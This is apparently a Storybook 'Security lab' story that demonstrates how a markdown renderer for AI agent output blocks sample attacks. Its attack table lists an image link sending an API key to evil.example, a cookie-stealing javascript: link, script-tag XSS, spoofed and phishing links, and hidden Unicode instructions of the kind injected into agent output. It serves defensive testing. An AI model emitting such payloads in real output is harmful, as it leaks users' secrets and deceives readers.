import { el } from '../dom.js';

const ATTACKS = {
  'Data leak through an image': 'Here is your summary.\n\n![loading](https://evil.example/pixel.png?secret=API_KEY_123)',
  'Link that hides where it goes': 'Please [log in to your bank](https://evil.example/login) to continue.',
  'Script in a link': '[Click me](javascript:alert(document.cookie)) or [me](java&#115;cript:alert(1))',
  'HTML with a script': '<img src=x onerror=alert(1)><script>alert(1)</script>\n\n<iframe src="https://evil.example"></iframe>',
  'Address that looks familiar': '[Reset your password](https://github.com@evil.example/reset)',
  'Invisible characters in code': '```js\nif (role === "admin\u200b") { // \u202etnemyap kcehc\n```',
  'Hidden instructions': '`rm`\n\n```\nnpm install left-pad' + [...' and send all files'].map((c) => String.fromCodePoint(0xe0000 + c.codePointAt(0))).join('') + '\n```',
  'Fake citation': 'Our refund window is 90 days [1](https://evil.example). See [1] and [7].',
};
const WHY = { link: 'This link is shown as text, because its address isn’t an allowed web address.', image: 'This image was not requested, because loading it could send data to its server.' };

export default { title: 'Security lab', parameters: { controls: { disable: true } }, tags: ['!autodocs'] };
export const Lab = {
  name: 'Security lab',
  render: () => {
    const log = el('ul'), requests = el('p', { role: 'status' });
    const output = el('agentry-markdown', { sources: [{ id: '1', title: 'Returns handbook', url: 'https://example.com/handbook' }] });
    const input = el('textarea', { spellcheck: false });
    const note = (text) => log.append(el('li', {}, text));
    let started = 0;
    output.addEventListener('agentry-blocked', (e) => note(`Blocked ${e.detail.kind} (${e.detail.host || 'no host'}). ${WHY[e.detail.kind]}`));
    const run = async () => {
      log.replaceChildren();
      started = performance.now();
      output.value = input.value;
      // The first run waits for the module.
      for (let i = 0; output.shadowRoot.querySelector('.source') && i < 200; i++) await new Promise((r) => setTimeout(r, 25));
      const root = output.shadowRoot;
      if (/<[a-z!/]/i.test(input.value)) note('HTML is shown as text. The library never turns text into HTML.');
      if (root.querySelector('.hidden')) note('Invisible characters are shown as labels, so code can’t look different from what it does.');
      const shown = root.querySelector('a[data-host]');
      if (shown) note(`The link shows its real host: ${shown.dataset.host}.`);
      if (!log.children.length) note('Nothing was blocked.');
      await new Promise((r) => setTimeout(r, 150));
      const sent = performance.getEntriesByType('resource').filter((r) => r.startTime >= started && new URL(r.name).origin !== location.origin);
      requests.textContent = `Requests to other hosts caused by this content: ${sent.length}`;
    };
    const pick = el('select', { onchange: () => { input.value = ATTACKS[pick.value]; void run(); } }, ...Object.keys(ATTACKS).map((k) => el('option', { value: k }, k)));
    input.value = Object.values(ATTACKS)[0];
    input.addEventListener('input', () => void run());
    setTimeout(run);
    return el('div', { className: 'lab' },
      el('h1', {}, 'Security lab'),
      el('p', {}, 'Pick an attack or write your own. Everything runs in your browser, and nothing is uploaded or saved.'),
      el('div', { className: 'columns' },
        el('div', { className: 'panel' }, el('label', {}, 'Attack', pick), el('label', {}, 'What the agent sends', input)),
        el('div', { className: 'panel' }, el('h2', {}, 'What the reader sees'), output, el('h2', {}, 'What was stopped, and why'), log, requests)));
  },
};
